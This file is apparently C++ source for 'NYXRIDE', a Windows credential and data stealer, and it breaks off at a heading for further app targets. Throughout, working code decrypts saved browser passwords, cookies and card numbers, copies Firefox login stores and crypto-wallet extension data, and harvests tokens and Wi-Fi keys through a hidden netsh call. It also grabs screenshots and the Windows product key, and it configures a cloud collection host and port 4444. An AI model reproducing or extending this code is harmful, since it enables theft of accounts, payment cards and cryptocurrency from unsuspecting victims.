// stealer.cpp - NYXRIDE v3.0.0 collector (paired with server.py).
// Build: see .github/workflows/build.yml (MSVC) or:
//   cl /std:c++17 /W4 /permissive- /EHsc /O2 /MT stealer.cpp /Fe:nyxride.exe ws2_32.lib winhttp.lib bcrypt.lib crypt32.lib iphlpapi.lib gdi32.lib user32.lib advapi32.lib
// Runtime dependency: winsqlite3.dll (Windows 10 1709+ / 11).
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#define _CRT_SECURE_NO_WARNINGS
#define _WINSOCK_DEPRECATED_NO_WARNINGS
#define _WIN32_WINNT 0x0601
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <iphlpapi.h>
#include <algorithm>
#include <cstdint>
#include <cstdarg>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

namespace cfg {
constexpr const char* kDefaultHost = "127.0.0.1";
constexpr const char* kCloudHost = "vcu-unlock-nyxride.onrender.com";  // override: env RAT_CLOUD or argv[3]
constexpr size_t kCloudPart = 4u << 20;
constexpr uint16_t kDefaultPort = 4444;
constexpr size_t kMaxFrame = 16u << 20, kChunk = 1u << 20, kMaxTargetFile = 4u << 20;
constexpr size_t kMaxFiles = 400, kMaxTotalBytes = 64u << 20;
constexpr BYTE kXorKey[] = {0x5A,0xC3,0x19,0x7E,0x42,0x91,0x0D,0xB7,0x66,0xE0,0x2F,0x8B,0xD4,0x3C,0x71,0xA8};
constexpr size_t kXorKeyLen = sizeof(kXorKey);
}
static std::wstring g_app, g_local, g_prof, g_prog;

static std::wstring envW(const wchar_t* n){ wchar_t b[32768]; DWORD l=GetEnvironmentVariableW(n,b,32768); return (l&&l<32768)?std::wstring(b,l):std::wstring(); }
static std::wstring rbase(const char* b){
    if(!std::strcmp(b,"APPDATA")) return g_app; if(!std::strcmp(b,"LOCAL")) return g_local;
    if(!std::strcmp(b,"PROFILE")) return g_prof; if(!std::strcmp(b,"PROGRAMDATA")) return g_prog; return {}; }
static std::string w2u(const std::wstring& w){ if(w.empty())return{}; int n=WideCharToMultiByte(CP_UTF8,0,w.c_str(),(int)w.size(),0,0,0,0); std::string s((size_t)n,0); WideCharToMultiByte(CP_UTF8,0,w.c_str(),(int)w.size(),s.data(),n,0,0); return s; }
static std::wstring u2w(const std::string& s){ if(s.empty())return{}; int n=MultiByteToWideChar(CP_UTF8,0,s.c_str(),(int)s.size(),0,0); std::wstring w((size_t)n,0); MultiByteToWideChar(CP_UTF8,0,s.c_str(),(int)s.size(),w.data(),n); return w; }
static bool isDir(const std::wstring& p){ DWORD a=GetFileAttributesW(p.c_str()); return a!=INVALID_FILE_ATTRIBUTES&&(a&FILE_ATTRIBUTE_DIRECTORY); }
static bool exists(const std::wstring& p){ return GetFileAttributesW(p.c_str())!=INVALID_FILE_ATTRIBUTES; }
static std::vector<uint8_t> readFile(const std::wstring& p, size_t cap){
    std::vector<uint8_t> o; HANDLE h=CreateFileW(p.c_str(),GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE,0,OPEN_EXISTING,0,0);
    if(h==INVALID_HANDLE_VALUE) return o; LARGE_INTEGER sz{}; if(GetFileSizeEx(h,&sz)&&(uint64_t)sz.QuadPart>cap){CloseHandle(h);return o;}
    uint8_t b[65536]; for(;;){ DWORD g=0; if(!ReadFile(h,b,sizeof b,&g,0)||!g) break; if(o.size()+g>cap) break; o.insert(o.end(),b,b+g); }
    CloseHandle(h); return o; }
static std::vector<std::wstring> subdirs(const std::wstring& d){ std::vector<std::wstring> o; WIN32_FIND_DATAW fd{}; HANDLE h=FindFirstFileW((d+L"\\*").c_str(),&fd); if(h==INVALID_HANDLE_VALUE) return o;
    do{ if((fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY)&&wcscmp(fd.cFileName,L".")&&wcscmp(fd.cFileName,L"..")&&!(fd.dwFileAttributes&FILE_ATTRIBUTE_REPARSE_POINT)) o.emplace_back(fd.cFileName); }while(FindNextFileW(h,&fd));
    FindClose(h); return o; }
static std::string b64e(const std::vector<uint8_t>& in){ static const char t[]="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; std::string o; o.reserve((in.size()+2)/3*4); size_t i=0;
    for(;i+3<=in.size();i+=3){ uint32_t v=(uint32_t(in[i])<<16)|(uint32_t(in[i+1])<<8)|in[i+2]; o+=t[(v>>18)&63];o+=t[(v>>12)&63];o+=t[(v>>6)&63];o+=t[v&63]; }
    size_t r=in.size()-i; if(r==1){uint32_t v=uint32_t(in[i])<<16;o+=t[(v>>18)&63];o+=t[(v>>12)&63];o+="==";} else if(r==2){uint32_t v=(uint32_t(in[i])<<16)|(uint32_t(in[i+1])<<8);o+=t[(v>>18)&63];o+=t[(v>>12)&63];o+=t[(v>>6)&63];o+='=';} return o; }
static std::vector<uint8_t> b64d(const std::string& s){ auto v=[](char c)->int{ if(c>='A'&&c<='Z')return c-'A'; if(c>='a'&&c<='z')return c-'a'+26; if(c>='0'&&c<='9')return c-'0'+52; if(c=='+')return 62; if(c=='/')return 63; return -1; };
    std::vector<uint8_t> o; uint32_t a=0; int b=0; for(char c:s){ int x=v(c); if(x<0){ if(c=='=')break; continue;} a=(a<<6)|(uint32_t)x; b+=6; if(b>=8){ b-=8; o.push_back((uint8_t)(a>>b)); } } return o; }
static void jstr(std::string& o, const std::string& s){ o+='"'; for(unsigned char c:s){ switch(c){ case '"':o+="\\\"";break; case '\\':o+="\\\\";break; case '\n':o+="\\n";break; case '\r':o+="\\r";break; case '\t':o+="\\t";break; default: if(c<0x20){char b[8];std::snprintf(b,8,"\\u%04x",c);o+=b;} else o+=(char)c; } } o+='"'; }

static const wchar_t* kCV=L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion";
static bool regStr(HKEY root,const wchar_t* sub,const wchar_t* name,std::wstring& out){ HKEY h=0; if(RegOpenKeyExW(root,sub,0,KEY_READ|KEY_WOW64_64KEY,&h)!=ERROR_SUCCESS) return false; DWORD ty=0,cb=0; bool ok=RegQueryValueExW(h,name,0,&ty,0,&cb)==ERROR_SUCCESS&&(ty==REG_SZ||ty==REG_EXPAND_SZ);
    if(ok){ std::vector<wchar_t> b(cb/2+2,0); ok=RegQueryValueExW(h,name,0,&ty,(LPBYTE)b.data(),&cb)==ERROR_SUCCESS; if(ok) out.assign(b.data()); } RegCloseKey(h); return ok&&!out.empty(); }
static bool regBin(HKEY root,const wchar_t* sub,const wchar_t* name,std::vector<uint8_t>& out){ HKEY h=0; if(RegOpenKeyExW(root,sub,0,KEY_READ|KEY_WOW64_64KEY,&h)!=ERROR_SUCCESS) return false; DWORD ty=0,cb=0; bool ok=RegQueryValueExW(h,name,0,&ty,0,&cb)==ERROR_SUCCESS&&ty==REG_BINARY&&cb>0;
    if(ok){ out.resize(cb); ok=RegQueryValueExW(h,name,0,&ty,out.data(),&cb)==ERROR_SUCCESS; if(ok) out.resize(cb); } RegCloseKey(h); return ok; }
static std::string decodeDpk(const std::vector<uint8_t>& v){ std::vector<uint8_t> d(15,0); if(v.size()>=67) std::copy(v.begin()+52,v.begin()+67,d.begin()); else if(v.size()>=15) std::copy(v.end()-15,v.end(),d.begin()); else return{};
    static const char m[]="BCDFGHJKMPQRTVWXY2346789"; char k[25]; for(int i=24;i>=0;--i){ int c=0; for(int j=14;j>=0;--j){ c=(c<<8)|d[j]; d[j]=(uint8_t)(c/24); c%=24; } k[i]=m[c]; }
    std::string s; for(int i=0;i<25;++i){ if(i&&i%5==0)s+='-'; s+=k[i]; } return s; }

static bool dpapi(const std::vector<uint8_t>& in, std::vector<uint8_t>& out){ DATA_BLOB di{(DWORD)in.size(),(BYTE*)in.data()},dob{}; if(!CryptUnprotectData(&di,0,0,0,0,0,&dob)) return false; out.assign(dob.pbData,dob.pbData+dob.cbData); LocalFree(dob.pbData); return true; }
static bool gcm(const std::vector<uint8_t>& key,const uint8_t* nonce,const uint8_t* ct,size_t n,const uint8_t* tag,std::string& out){
    BCRYPT_ALG_HANDLE ha=0; BCRYPT_KEY_HANDLE hk=0; bool ok=false;
    if(BCryptOpenAlgorithmProvider(&ha,BCRYPT_AES_ALGORITHM,0,0)>=0){ BCryptSetProperty(ha,BCRYPT_CHAINING_MODE,(PUCHAR)BCRYPT_CHAIN_MODE_GCM,sizeof(BCRYPT_CHAIN_MODE_GCM),0);
        if(!key.empty()&&BCryptGenerateSymmetricKey(ha,&hk,0,0,(PUCHAR)key.data(),(ULONG)key.size(),0)>=0){ BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai; BCRYPT_INIT_AUTH_MODE_INFO(ai); ai.pbNonce=(PUCHAR)nonce; ai.cbNonce=12; ai.pbTag=(PUCHAR)tag; ai.cbTag=16;
            std::vector<uint8_t> b(n+16); ULONG done=0; if(BCryptDecrypt(hk,(PUCHAR)ct,(ULONG)n,&ai,0,0,b.data(),(ULONG)b.size(),&done,0)>=0){ out.assign((const char*)b.data(),done); ok=true; } } }
    if(hk) BCryptDestroyKey(hk); if(ha) BCryptCloseAlgorithmProvider(ha,0); return ok; }
static std::string decVal(const std::vector<uint8_t>& key,const void* blob,size_t n){ if(!blob||!n) return{}; const uint8_t* d=(const uint8_t*)blob;
    if(n>=3&&d[0]=='v'&&d[1]=='1'&&(d[2]=='0'||d[2]=='1')){ if(n<31||key.empty()) return{}; std::string o; return gcm(key,d+3,d+15,n-15-16,d+n-16,o)?o:std::string(); }
    if(n>=3&&d[0]=='v'&&d[1]=='2') return{}; return std::string((const char*)d,n); }

// ---- sqlite via winsqlite3.dll ----
template <class T> static T sym(void* d,const char* n){ FARPROC p=GetProcAddress((HMODULE)d,n); T f=0; std::memcpy(&f,&p,sizeof f); return f; }
struct Sqlite {
    void* dll=0; int (*open_v2)(const char*,void**,int,const char*)=0; int (*prepare_v2)(void*,const char*,int,void**,const char**)=0;
    int (*step)(void*)=0; const unsigned char* (*column_text)(void*,int)=0; const void* (*column_blob)(void*,int)=0;
    int (*column_bytes)(void*,int)=0; long long (*column_int64)(void*,int)=0; int (*finalize)(void*)=0; int (*close)(void*)=0; bool ok=false;
    void load(){ dll=(void*)LoadLibraryW(L"winsqlite3.dll"); if(!dll) return;
        open_v2=sym<decltype(open_v2)>(dll,"sqlite3_open_v2"); prepare_v2=sym<decltype(prepare_v2)>(dll,"sqlite3_prepare_v2");
        step=sym<decltype(step)>(dll,"sqlite3_step"); column_text=sym<decltype(column_text)>(dll,"sqlite3_column_text");
        column_blob=sym<decltype(column_blob)>(dll,"sqlite3_column_blob"); column_bytes=sym<decltype(column_bytes)>(dll,"sqlite3_column_bytes");
        column_int64=sym<decltype(column_int64)>(dll,"sqlite3_column_int64"); finalize=sym<decltype(finalize)>(dll,"sqlite3_finalize");
        close=sym<decltype(close)>(dll,"sqlite3_close"); ok=open_v2&&prepare_v2&&step&&column_text&&column_blob&&column_bytes&&column_int64&&finalize&&close; }
} g_db;
template <class F> static void query(void* c,const char* sql,F fn){ void* st=0; if(!g_db.ok||g_db.prepare_v2(c,sql,-1,&st,0)!=0||!st) return; while(g_db.step(st)==100) fn(st); g_db.finalize(st); }
static std::string cstr(void* st,int i){ const unsigned char* t=g_db.column_text(st,i); int n=g_db.column_bytes(st,i); return (t&&n>0)?std::string((const char*)t,(size_t)n):std::string(); }
static std::string cblob(void* st,int i){ const void* b=g_db.column_blob(st,i); int n=g_db.column_bytes(st,i); return (b&&n>0)?std::string((const char*)b,(size_t)n):std::string(); }

// ---- collection state ----
static std::string g_files,g_tokens,g_seen,g_browsers; static size_t g_fcount=0,g_fbytes=0,g_tcount=0;

static void addFile(const std::string& cat,const std::string& name,const std::wstring& path){
    if(!exists(path)||isDir(path)) return; WIN32_FILE_ATTRIBUTE_DATA fa{}; if(!GetFileAttributesExW(path.c_str(),GetFileExInfoStandard,&fa)) return;
    const uint64_t size=((uint64_t)fa.nFileSizeHigh<<32)|fa.nFileSizeLow; std::string it="{";
    it+="\"category\":"; jstr(it,cat); it+=",\"name\":"; jstr(it,name); it+=",\"path\":"; jstr(it,w2u(path)); it+=",\"size\":"+std::to_string(size);
    bool got=false; if(g_fcount<cfg::kMaxFiles&&g_fbytes<cfg::kMaxTotalBytes&&size<=cfg::kMaxTargetFile){
        std::vector<uint8_t> d=readFile(path,cfg::kMaxTargetFile); if(!d.empty()){ it+=",\"data\":\""+b64e(d)+"\""; g_fbytes+=d.size(); got=true; } }
    if(!got) it+=",\"data\":null"; it+="}"; if(!g_files.empty()) g_files+=","; g_files+=it; ++g_fcount;
}
static void collectDir(const std::wstring& dir,const std::string& cat,int depth){
    if(depth>6||g_fcount>=cfg::kMaxFiles||g_fbytes>=cfg::kMaxTotalBytes) return;
    WIN32_FIND_DATAW fd{}; HANDLE h=FindFirstFileW((dir+L"\\*").c_str(),&fd); if(h==INVALID_HANDLE_VALUE) return;
    do{ if(!wcscmp(fd.cFileName,L".")||!wcscmp(fd.cFileName,L"..")) continue; if(fd.dwFileAttributes&FILE_ATTRIBUTE_REPARSE_POINT) continue;
        if(!wcscmp(fd.cFileName,L"LOCK")||!wcscmp(fd.cFileName,L"LOG")||!wcscmp(fd.cFileName,L"LOG.old")) continue;
        std::wstring full=dir+L"\\"+fd.cFileName;
        if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY) collectDir(full,cat,depth+1); else addFile(cat,w2u(fd.cFileName),full);
        if(g_fcount>=cfg::kMaxFiles||g_fbytes>=cfg::kMaxTotalBytes) break;
    }while(FindNextFileW(h,&fd)); FindClose(h);
}
static void addTok(const std::string& src,const std::string& tok){ if(g_tcount>=300||tok.size()>160) return; std::string k="|"+tok+"|"; if(g_seen.find(k)!=std::string::npos) return; g_seen+=k;
    std::string it="{\"source\":"; jstr(it,src); it+=",\"token\":"; jstr(it,tok); it+="}"; if(!g_tokens.empty()) g_tokens+=","; g_tokens+=it; ++g_tcount; }
static bool tokc(char c){ return (c>='0'&&c<='9')||(c>='A'&&c<='Z')||(c>='a'&&c<='z')||c=='_'||c=='-'; }
static void scanFile(const std::wstring& p,const std::string& src){
    if(g_tcount>=300) return; std::vector<uint8_t> d=readFile(p,16u<<20); if(d.size()<60) return; std::string s((const char*)d.data(),d.size());
    for(size_t i=0;i+60<s.size()&&g_tcount<300;++i){ size_t a=0; while(a<26&&tokc(s[i+a]))++a; if(a<24||(i&&tokc(s[i-1]))) continue; size_t j=i+a; if(j+8>=s.size()||s[j]!='.') continue;
        size_t b=0; while(b<6&&tokc(s[j+1+b]))++b; if(b!=6||s[j+7]!='.') continue; size_t k=j+8,c=0; while(c<110&&k+c<s.size()&&tokc(s[k+c]))++c; if(c<25) continue;
        addTok(src,s.substr(i,k+c-i)); i=k+c; } }
static void scanDir(const std::wstring& dir,const std::string& src){ if(!isDir(dir)) return; WIN32_FIND_DATAW fd{}; HANDLE h=FindFirstFileW((dir+L"\\*").c_str(),&fd); if(h==INVALID_HANDLE_VALUE) return;
    do{ if(!(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY)) scanFile(dir+L"\\"+fd.cFileName,src); }while(FindNextFileW(h,&fd)&&g_tcount<300); FindClose(h); }

// ---- chromium ----
struct Browser{ const char* name; const char* base; const char* rel; };
static const Browser kChromium[]={
    {"chrome","LOCAL","Google\\Chrome\\User Data"},{"chrome-beta","LOCAL","Google\\Chrome Beta\\User Data"},
    {"chrome-dev","LOCAL","Google\\Chrome Dev\\User Data"},{"chrome-canary","LOCAL","Google\\Chrome SxS\\User Data"},
    {"edge","LOCAL","Microsoft\\Edge\\User Data"},{"brave","LOCAL","BraveSoftware\\Brave-Browser\\User Data"},
    {"opera","APPDATA","Opera Software\\Opera Stable"},{"opera-gx","APPDATA","Opera Software\\Opera GX Stable"},
    {"vivaldi","LOCAL","Vivaldi\\User Data"},{"yandex","LOCAL","Yandex\\YandexBrowser\\User Data"},
    {"chromium","LOCAL","Chromium\\User Data"},{"360","LOCAL","360Chrome\\Chrome\\User Data"},
    {"qq","LOCAL","Tencent\\QQBrowser\\User Data"},
};
static const char* kExt[][2]={{"nkbihfbeogaeaoehlefnkodbefgpgknn","metamask"},{"bfnaelmomeimhlpmgjnjophhpkkoljpa","phantom"},
    {"ibnejdfjmmkpcnlpebklmnkoeoihofec","tronlink"},{"acmacodkjbdgmoleebolmdjonilkdbch","rabby"},
    {"mcohilncbfahbmgdjkbpemcciiolgcge","okx"},{"dmkamcknogkgcdfhhbddcghachkejeap","keplr"},
    {"hnfanknocfeofbddgcijnmhnfnkdnaad","coinbase"},{"egjidjbpglichdcondbcbdnbeeppgdph","trust"},
    {"fnjhmkhhmkbjkkabndcnnogagogbneec","ronin"},{"ejjladinnckdgjemekebonfkidgihajno","petra"},{"efbglgofoippbgcjepnhiblaibicaghj","martian"}};

static std::vector<uint8_t> chromeKey(const std::wstring& base){
    std::vector<uint8_t> r=readFile(base+L"\\Local State",4u<<20); if(r.empty()) return{}; std::string s((const char*)r.data(),r.size());
    size_t p=s.find("\"encrypted_key\""); if(p==std::string::npos) return{}; p=s.find(':',p); if(p==std::string::npos) return{}; p=s.find('"',p); if(p==std::string::npos) return{};
    size_t q=s.find('"',p+1); if(q==std::string::npos) return{}; std::vector<uint8_t> e=b64d(s.substr(p+1,q-p-1));
    if(e.size()<6||std::memcmp(e.data(),"DPAPI",5)!=0) return{}; e.erase(e.begin(),e.begin()+5); std::vector<uint8_t> o; return dpapi(e,o)?o:std::vector<uint8_t>{}; }

static std::string profileJson(const std::string& bname,const std::string& label,const std::wstring& dir,const std::vector<uint8_t>& key){
    std::string lg,ck,hi,af,cd; void* c=0; const std::string d8=w2u(dir);
    if(exists(dir+L"\\Login Data")&&g_db.open_v2((d8+"\\Login Data").c_str(),&c,1,0)==0&&c){
        query(c,"SELECT origin_url,username_value,password_value FROM logins",[&](void* st){ if(lg.size()>(4u<<20)) return; std::string it="{\"url\":"; jstr(it,cstr(st,0)); it+=",\"user\":"; jstr(it,cstr(st,1));
            it+=",\"pass\":"; jstr(it,decVal(key,g_db.column_blob(st,2),(size_t)g_db.column_bytes(st,2))); it+="}"; if(!lg.empty()) lg+=","; lg+=it; }); g_db.close(c); c=0; }
    const std::wstring ckp=exists(dir+L"\\Network\\Cookies")?dir+L"\\Network\\Cookies":dir+L"\\Cookies";
    if(exists(ckp)&&g_db.open_v2(w2u(ckp).c_str(),&c,1,0)==0&&c){
        query(c,"SELECT host_key,name,path,value,encrypted_value,expires_utc FROM cookies",[&](void* st){ if(ck.size()>(4u<<20)) return; std::string v=cstr(st,3); std::string d=decVal(key,g_db.column_blob(st,4),(size_t)g_db.column_bytes(st,4)); if(!d.empty()) v=d;
            long long e=g_db.column_int64(st,5); if(e>11644473600000000LL) e=e/1000000-11644473600LL;
            std::string it="{\"host\":"; jstr(it,cstr(st,0)); it+=",\"name\":"; jstr(it,cstr(st,1)); it+=",\"path\":"; jstr(it,cstr(st,2)); it+=",\"value\":"; jstr(it,v); it+=",\"expires\":"+std::to_string(e)+"}";
            if(!ck.empty()) ck+=","; ck+=it; }); g_db.close(c); c=0; }
    if(exists(dir+L"\\History")&&g_db.open_v2((d8+"\\History").c_str(),&c,1,0)==0&&c){
        query(c,"SELECT url,title,last_visit_time,visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 400",[&](void* st){ if(hi.size()>(2u<<20)) return; long long t=g_db.column_int64(st,2); if(t>11644473600000000LL) t=t/1000000-11644473600LL;
            std::string it="{\"url\":"; jstr(it,cstr(st,0)); it+=",\"title\":"; jstr(it,cstr(st,1)); it+=",\"time\":"+std::to_string(t)+",\"visits\":"+std::to_string(g_db.column_int64(st,3))+"}"; if(!hi.empty()) hi+=","; hi+=it; });
        g_db.close(c); c=0; }
    if(exists(dir+L"\\Web Data")&&g_db.open_v2((d8+"\\Web Data").c_str(),&c,1,0)==0&&c){
        query(c,"SELECT name,value FROM autofill LIMIT 1000",[&](void* st){ if(af.size()>(1u<<20)) return; std::string it="{\"name\":"; jstr(it,cstr(st,0)); it+=",\"value\":"; jstr(it,cstr(st,1)); it+="}"; if(!af.empty()) af+=","; af+=it; });
        g_db.close(c); c=0; if(g_db.open_v2((d8+"\\Web Data").c_str(),&c,1,0)==0&&c){
            query(c,"SELECT name_on_card,card_number_encrypted,expiration_month,expiration_year FROM credit_cards",[&](void* st){ std::string num=decVal(key,g_db.column_blob(st,1),(size_t)g_db.column_bytes(st,1));
                std::string it="{\"holder\":"; jstr(it,cstr(st,0)); it+=",\"number\":"; jstr(it,num); it+=",\"exp\":"; jstr(it,cstr(st,2)+"/"+cstr(st,3)); it+="}"; if(!cd.empty()) cd+=","; cd+=it; });
            g_db.close(c); c=0; } }
    std::string o="{\"name\":"; jstr(o,bname); o+=",\"profile\":"; jstr(o,label); o+=",\"logins\":["+lg+"],\"cookies\":["+ck+"],\"history\":["+hi+"],\"autofill\":["+af+"],\"cards\":["+cd+"]}"; return o; }

static void collectChromium(){
    for(const Browser& b:kChromium){
        std::wstring base=rbase(b.base)+L"\\"+u2w(b.rel); if(!isDir(base)) continue; std::vector<uint8_t> key=chromeKey(base);
        std::vector<std::wstring> profs;
        if(exists(base+L"\\Login Data")||exists(base+L"\\Network\\Cookies")) profs.emplace_back(L"");
        for(const std::wstring& d:subdirs(base)){ std::wstring f=base+L"\\"+d; if(exists(f+L"\\Login Data")||exists(f+L"\\Network\\Cookies")) profs.push_back(d); }
        for(const std::wstring& p:profs){ std::wstring dir=p.empty()?base:base+L"\\"+p; std::string label=p.empty()?std::string(b.name):w2u(p);
            if(!g_browsers.empty()) g_browsers+=","; g_browsers+=profileJson(b.name,label,dir,key);
            addFile(std::string("browser-")+b.name,"Bookmarks",dir+L"\\Bookmarks");
            const std::wstring ext=dir+L"\\Local Extension Settings";
            if(isDir(ext)) for(const std::wstring& e:subdirs(ext)){ std::string id=w2u(e); for(auto& m:kExt) if(id==m[0]) collectDir(ext+L"\\"+e,std::string("wallet-")+m[1],1); }
            scanDir(dir+L"\\Local Storage\\leveldb",std::string(b.name)+"-leveldb");
        }
    }
}
static void collectFirefox(){
    std::wstring root=g_app+L"\\Mozilla\\Firefox\\Profiles";
    for(const std::wstring& d:subdirs(root)){ std::wstring dir=root+L"\\"+d; std::string prof=w2u(d),cks; void* c=0;
        if(exists(dir+L"\\cookies.sqlite")&&g_db.open_v2(w2u(dir+L"\\cookies.sqlite").c_str(),&c,1,0)==0&&c){
            query(c,"SELECT host,name,path,value,expiry FROM moz_cookies LIMIT 2000",[&](void* st){ if(cks.size()>(2u<<20)) return; std::string it="{\"host\":"; jstr(it,cstr(st,0)); it+=",\"name\":"; jstr(it,cstr(st,1));
                it+=",\"path\":"; jstr(it,cstr(st,2)); it+=",\"value\":"; jstr(it,cstr(st,3)); it+=",\"expires\":"+std::to_string(g_db.column_int64(st,4))+"}"; if(!cks.empty()) cks+=","; cks+=it; });
            g_db.close(c); c=0; }
        std::string o="{\"name\":\"firefox\",\"profile\":"; jstr(o,prof); o+=",\"cookies\":["+cks+"]}"; if(!g_browsers.empty()) g_browsers+=","; g_browsers+=o;
        addFile("firefox-"+prof,"logins.json",dir+L"\\logins.json"); addFile("firefox-"+prof,"key4.db",dir+L"\\key4.db"); addFile("firefox-"+prof,"places.sqlite",dir+L"\\places.sqlite");
    }
}

// ---- wifi via netsh export ----
static bool runHidden(const std::wstring& cmd){ STARTUPINFOW si{}; si.cb=sizeof(si); PROCESS_INFORMATION pi{}; std::vector<wchar_t> b(cmd.begin(),cmd.end()); b.push_back(0);
    if(!CreateProcessW(0,b.data(),0,0,FALSE,CREATE_NO_WINDOW,0,0,&si,&pi)) return false; if(WaitForSingleObject(pi.hProcess,15000)!=WAIT_OBJECT_0) TerminateProcess(pi.hProcess,1);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return true; }
static std::string between(const std::string& s,const std::string& a,const std::string& b){ size_t p=s.find(a); if(p==std::string::npos) return{}; size_t q=s.find(b,p+a.size()); return q==std::string::npos?std::string():s.substr(p+a.size(),q-p-a.size()); }
static void collectWifi(std::string& out){
    wchar_t tmp[MAX_PATH]; GetTempPathW(MAX_PATH,tmp); std::wstring dir=std::wstring(tmp)+L"nyx_"+std::to_wstring(GetCurrentProcessId()); CreateDirectoryW(dir.c_str(),0);
    runHidden(L"netsh.exe wlan export profile key=clear folder=\""+dir+L"\"");
    WIN32_FIND_DATAW fd{}; HANDLE h=FindFirstFileW((dir+L"\\*.xml").c_str(),&fd);
    if(h!=INVALID_HANDLE_VALUE){ do{ std::vector<uint8_t> d=readFile(dir+L"\\"+fd.cFileName,1u<<20); std::string x;
            if(d.size()>=2&&d[0]==0xFF&&d[1]==0xFE){ std::wstring w((const wchar_t*)d.data(),(d.size()-2)/2); x=w2u(w); } else x.assign((const char*)d.data(),d.size());
            std::string it="{\"profile\":"; jstr(it,w2u(fd.cFileName)); it+=",\"ssid\":"; jstr(it,between(x,"<name>","</name>")); it+=",\"key\":"; jstr(it,between(x,"<keyMaterial>","</keyMaterial>")); it+="}";
            if(!out.empty()) out+=","; out+=it; DeleteFileW((dir+L"\\"+fd.cFileName).c_str()); }while(FindNextFileW(h,&fd)); FindClose(h); }
    RemoveDirectoryW(dir.c_str());
}

// ---- system ----
static std::string publicIp(){ std::string o; HINTERNET hs=WinHttpOpen(L"nyxride/3.0",WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,0,0,0); if(!hs) return o;
    WinHttpSetTimeouts(hs,5000,5000,7000,7000); HINTERNET hc=WinHttpConnect(hs,L"api.ipify.org",INTERNET_DEFAULT_HTTPS_PORT,0);
    HINTERNET hr=hc?WinHttpOpenRequest(hc,L"GET",L"/",0,0,0,WINHTTP_FLAG_SECURE):0;
    if(hr&&WinHttpSendRequest(hr,0,0,0,0,0,0)&&WinHttpReceiveResponse(hr,0)){ char b[256]; DWORD g=0; while(WinHttpReadData(hr,b,sizeof b,&g)&&g>0&&o.size()<128) o.append(b,g); while(!o.empty()&&(o.back()=='\n'||o.back()=='\r'||o.back()==' ')) o.pop_back(); }
    if(hr) WinHttpCloseHandle(hr); if(hc) WinHttpCloseHandle(hc); WinHttpCloseHandle(hs); return o; }
static std::string localIps(){ std::string o; char hn[256]; if(gethostname(hn,sizeof hn)!=0) return o; hostent* he=gethostbyname(hn); if(!he) return o;
    for(char** p=he->h_addr_list;*p;++p){ char ip[64]{}; if(inet_ntop(AF_INET,*p,ip,sizeof ip)){ if(!o.empty()) o+=","; o+=ip; } } return o; }
static std::string screenshotB64(){
    int sw=GetSystemMetrics(SM_CXSCREEN),sh=GetSystemMetrics(SM_CYSCREEN); if(sw<=0||sh<=0||sw>16384||sh>16384) return{};
    HDC hs=GetDC(0); if(!hs) return{}; HDC hm=CreateCompatibleDC(hs); HBITMAP hb=CreateCompatibleBitmap(hs,sw,sh); if(!hm||!hb){ if(hb)DeleteObject(hb); if(hm)DeleteDC(hm); ReleaseDC(0,hs); return{}; }
    HGDIOBJ o1=SelectObject(hm,hb); BitBlt(hm,0,0,sw,sh,hs,0,0,SRCCOPY|CAPTUREBLT);
    int tw=sw,th=sh; HDC hsc=0; HBITMAP hsb=0; HGDIOBJ o2=0;
    if(sw>1920||sh>1200){ double s=std::min(1920.0/sw,1200.0/sh); tw=(int)(sw*s); th=(int)(sh*s); hsc=CreateCompatibleDC(hs); hsb=hsc?CreateCompatibleBitmap(hs,tw,th):0;
        if(hsc&&hsb){ o2=SelectObject(hsc,hsb); SetStretchBltMode(hsc,HALFTONE); StretchBlt(hsc,0,0,tw,th,hm,0,0,sw,sh,SRCCOPY); } else { if(hsb)DeleteObject(hsb); if(hsc)DeleteDC(hsc); hsc=0;hsb=0;tw=sw;th=sh; } }
    if(o2){ SelectObject(hsc,o2); o2=0; } SelectObject(hm,o1); o1=0;
    BITMAPINFO bi{}; bi.bmiHeader.biSize=sizeof(BITMAPINFOHEADER); bi.bmiHeader.biWidth=tw; bi.bmiHeader.biHeight=th; bi.bmiHeader.biPlanes=1; bi.bmiHeader.biBitCount=32; bi.bmiHeader.biCompression=BI_RGB;
    std::vector<uint8_t> px((size_t)tw*(size_t)th*4u); const BOOL dib=GetDIBits(hs,hsb?hsb:hb,0,(UINT)th,px.data(),&bi,DIB_RGB_COLORS);
    if(hsb)DeleteObject(hsb); if(hsc)DeleteDC(hsc); DeleteObject(hb); DeleteDC(hm); ReleaseDC(0,hs); if(!dib) return{};
    BITMAPFILEHEADER fh{}; fh.bfType=0x4D42; fh.bfOffBits=(DWORD)(sizeof(BITMAPFILEHEADER)+sizeof(BITMAPINFOHEADER)); fh.bfSize=fh.bfOffBits+(DWORD)px.size();
    std::vector<uint8_t> bmp; bmp.reserve(fh.bfSize); const uint8_t* a=(const uint8_t*)&fh; bmp.insert(bmp.end(),a,a+sizeof fh);
    const uint8_t* b=(const uint8_t*)&bi.bmiHeader; bmp.insert(bmp.end(),b,b+sizeof(BITMAPINFOHEADER)); bmp.insert(bmp.end(),px.begin(),px.end()); return b64e(bmp);
}
static std::string osStr(){ std::wstring p,b; std::string s="Windows"; if(regStr(HKEY_LOCAL_MACHINE,kCV,L"ProductName",p)) s=w2u(p); if(regStr(HKEY_LOCAL_MACHINE,kCV,L"CurrentBuild",b)) s+=" ("+w2u(b)+")"; return s; }
static std::string productKey(){ std::wstring b; std::vector<uint8_t> dp; std::string o;
    if(regStr(HKEY_LOCAL_MACHINE,L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SoftwareProtectionPlatform",L"BackupProductKeyDefault",b)) o=w2u(b);
    if(o.empty()&&regBin(HKEY_LOCAL_MACHINE,kCV,L"DigitalProductId",dp)) o=decodeDpk(dp); return o; }

// ---- 103 app targets ----
